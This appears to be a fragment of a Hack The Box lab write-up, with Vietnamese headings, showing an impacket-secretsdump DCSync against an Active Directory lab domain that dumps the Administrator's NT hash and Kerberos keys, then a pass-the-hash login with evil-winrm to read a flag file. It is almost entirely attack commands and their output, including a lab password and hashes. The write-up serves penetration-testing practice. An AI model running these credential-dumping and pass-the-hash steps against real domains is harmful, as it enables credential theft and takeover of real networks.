```

### Tấn công
```bash
                                                                                                                                                                                                                                            
┌──(ddq㉿kali)-[~/HTB/ligolo]
└─$ impacket-secretsdump -just-dc INLANEFREIGHT/tpetty:Sup3rS3cur3D0m@inU2eR@172.16.6.3 -just-dc-user administrator 
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:27dedb1dab4d8545c6e1c66fba077da0:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:a76102a5617bffb1ea84ba0052767992823fd414697e81151f7de21bb41b1857
Administrator:aes128-cts-hmac-sha1-96:69e27df2550c5c270eca1d8ce5c46230
Administrator:des-cbc-md5:c2d9c892f2e6f2dc
[*] Cleaning up... 
                                                                                                                
```
### login 
```bash
┌──(ddq㉿kali)-[~/HTB]
└─$ evil-winrm -i 172.16.6.3 -u Administrator -H 27dedb1dab4d8545c6e1c66fba077da0
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> 
Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> type C:\Users\Administrator\Desktop\flag.txt
r3plicat1on_m@st3r!
*Evil-WinRM* PS C:\Users\Administrator\Documents> 

```


